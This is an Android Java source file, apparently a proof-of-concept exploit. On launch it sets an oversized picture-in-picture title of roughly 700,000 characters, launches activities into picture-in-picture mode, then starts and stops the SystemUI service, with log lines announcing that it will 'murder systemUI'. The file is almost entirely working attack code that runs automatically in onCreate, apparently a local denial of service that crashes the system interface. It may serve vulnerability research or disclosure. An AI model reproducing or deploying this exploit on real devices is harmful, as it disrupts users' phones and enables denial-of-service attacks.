package com.poctest;

import android.app.Activity;
import android.app.ActivityManager;
import android.app.ActivityOptions;
import android.app.PictureInPictureParams;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.graphics.Rect;
import android.os.Bundle;
import android.graphics.Color;
import android.widget.TextView;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.util.Log;
import android.util.Rational;

import java.util.List;

public class MainActivity extends Activity {

    public void pocRun() {
        new Thread(()->{
            StringBuilder stringBuilder = new StringBuilder();
            for (int i = 0;i<7*1024;i++) {
                stringBuilder.append(
                        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" +
                        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
                );
            }
            PictureInPictureParams.Builder pocBuilder = new PictureInPictureParams.Builder();
            pocBuilder.setTitle(stringBuilder.toString());
            System.out.println("PAYLOAD-APP poc ready!");

            setPictureInPictureParams(pocBuilder.build());
            ActivityOptions options = ActivityOptions.makeLaunchIntoPip(new PictureInPictureParams.Builder().build());
            startActivity(new Intent(this,EmptyActivity.class),options.toBundle());
            System.out.println("PAYLOAD-APP send poc!");
            startActivity(new Intent(this, NewTaskActivity.class).setFlags(Intent.FLAG_ACTIVITY_NEW_TASK));

            System.out.println("PAYLOAD will murder systemUI after 3s");
            try {
                Thread.sleep(3000);
            } catch (InterruptedException e) {
                throw new RuntimeException(e);
            }
            Intent intent = new Intent().setComponent(
                    ComponentName.unflattenFromString("com.android.systemui/com.android.systemui.SystemUIService")
            );
            startForegroundService(intent);
            System.out.println("PAYLOAD murder happen!!");
            stopService(intent);

        }).start();
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.main);
        // 强制窗口背景颜色，确保在设备/模拟器上能看到高对比深色主题
        getWindow().getDecorView().setBackgroundColor(Color.parseColor("#1E1E1E"));

        // 以编程方式设置文本，防止资源缓存导致旧文本显示
        TextView title = findViewById(R.id.title);
        if (title != null) {
            title.setText(getString(R.string.main_title));
            title.setTextColor(Color.WHITE);
        }
        // subtitle removed

        // 自动启动 POC
        pocRun();
    }
}
